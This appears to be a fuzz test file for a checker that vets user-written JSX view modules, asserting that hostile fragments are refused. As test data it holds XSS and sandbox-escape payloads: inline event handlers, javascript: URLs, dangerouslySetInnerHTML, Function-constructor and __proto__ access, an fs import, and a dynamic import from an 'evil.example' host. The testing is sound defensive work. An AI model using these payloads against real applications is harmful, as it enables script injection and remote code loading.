/**
 * Fuzzing the checker and the realm behind it.
 *
 * Three properties: the checker is total, it refuses every hostile fragment
 * wherever one lands in an otherwise valid module, and nothing it accepts
 * renders a refused element, an event handler, a link or a remote source,
 * whatever the props carry. Counterexamples the fuzzer found are kept as
 * `examples`, so each runs on every run.
 */
import { Effect, Exit, Redacted } from "effect"
import * as fc from "fast-check"
import { describe, expect, it } from "vitest"
import { ViewCode } from "../src/index.ts"
import { refusedElements, refusedNames, refusedProperties } from "../src/internal/vocabulary.ts"
import { components } from "./fixtures/modules.ts"
import { realmProperties } from "./fixtures/realmProperties.ts"

const check = (source: string) => Effect.runSync(Effect.exit(ViewCode.check(source, { components })))

/** A module with one hole in each place a fragment can go. */
const host = (
  hole: { readonly top?: string; readonly body?: string; readonly jsx?: string; readonly attribute?: string }
) =>
  `import { Card } from "@smthrs/ui"
${hole.top ?? ""}
export default function View({ props }: { props: { title: string } }) {
  ${hole.body ?? ""}
  return <Card><p className="a" ${hole.attribute ?? ""}>{props.title}</p>${hole.jsx ?? ""}</Card>
}
`

const lowerFirst = (text: string) => text.slice(0, 1).toLowerCase() + text.slice(1)

const hostile: fc.Arbitrary<Parameters<typeof host>[0]> = fc.oneof(
  fc.constantFrom(...refusedProperties).map((name) => ({ jsx: `<Card.${name} />` })),
  fc.constantFrom(...refusedNames).map((name) => ({ jsx: `<${name}.View />` })),
  fc.constantFrom(...refusedNames).filter((name) => /^[A-Z]/.test(name)).map((name) => ({ jsx: `<${name} />` })),
  fc.constantFrom(...refusedNames).map((name) => ({ body: `const value = ${name}` })),
  fc.constantFrom(...refusedNames).map((name) => ({ jsx: `{String(${name})}` })),
  fc.mixedCase(fc.constantFrom(...refusedElements)).map((element) => ({ jsx: `<${lowerFirst(element)} />` })),
  fc.tuple(fc.mixedCase(fc.constant("on")), fc.stringMatching(/^[A-Za-z]{1,12}$/)).map(([on, rest]) => ({
    attribute: `${on}${rest}="alert(1)"`
  })),
  fc.mixedCase(fc.constantFrom("href", "src", "action", "formAction", "srcSet", "srcdoc", "dangerouslySetInnerHTML"))
    .map((
      name
    ) => ({ attribute: `${name}={props.title}` })),
  fc.tuple(fc.mixedCase(fc.constantFrom("javascript", "vbscript")), fc.stringMatching(/^[ \t]{0,3}$/)).map((
    [scheme, gap]
  ) => ({ body: `const url = ${JSON.stringify(`${scheme}${gap}:alert(1)`)}` })),
  fc.constantFrom(
    { body: "import(\"https://evil.example/x.js\")" },
    { body: "const meta = import.meta" },
    { body: "const f = (() => 1).constructor" },
    { body: "const p = ({})[\"__proto__\"]" },
    { body: "const r = Math.random()" },
    { body: "debugger" },
    { top: "import { readFileSync } from \"fs\"" },
    { top: "export * from \"react\"" },
    { top: "export const leak = 1" },
    { body: "const s = \"<!--\"" },
    { jsx: "<div dangerouslySetInnerHTML={{ __html: props.title }} />" }
  )
)

describe("ViewCode.check, fuzzed", () => {
  it("never throws, and every refusal names at least one problem", () => {
    fc.assert(
      fc.property(
        fc.oneof(fc.string({ unit: "binary", maxLength: 400 }), fc.string({ unit: "grapheme-ascii", maxLength: 400 })),
        (source) => {
          const exit = check(source)
          if (Exit.isFailure(exit)) {
            const error = exit.cause.reasons[0]
            expect(error?._tag).toBe("Fail")
            const failure = (error as { readonly error: ViewCode.ViewCodeError }).error
            expect(["too_large", "malformed_text", "syntax", "refused"]).toContain(failure.reason)
            expect(Redacted.value(failure.problems).length).toBeGreaterThan(0)
          }
        }
      ),
      {
        numRuns: 500,
        examples: [
          // Counterexamples where @babel/parser and sucrase disagree: each must stay a typed syntax error.
          ["export default function View() { return 'y'<T,>as\"x\" }"],
          ["export default function View() { return yieldxxdefault&amp;declare;abstract }"],
          ["export default function View() { return accessor\ndeclare;satisfies1 }"]
        ]
      }
    )
  })

  it("refuses every hostile fragment, wherever it lands", () => {
    fc.assert(
      fc.property(hostile, (hole) => {
        expect(Exit.isFailure(check(host(hole)))).toBe(true)
      }),
      {
        numRuns: 1_000,
        examples: [
          // A handler whose name is only `on` plus one letter.
          [{ attribute: "onA=\"x\"" }],
          // A tab between the scheme and its colon.
          [{ body: "const url = \"JaVaScRiPt\\t:alert(1)\"" }],
          // An SVG element whose lowercase form is refused.
          [{ jsx: "<foreignObject />" }],
          [{ jsx: "<Card.constructor />" }],
          [{ jsx: "<window.View />" }],
          [{ jsx: "<Function />" }]
        ]
      }
    )
  })

  it("accepts the host module with no fragment", () => {
    expect(Exit.isSuccess(check(host({})))).toBe(true)
  })
})

realmProperties(1)
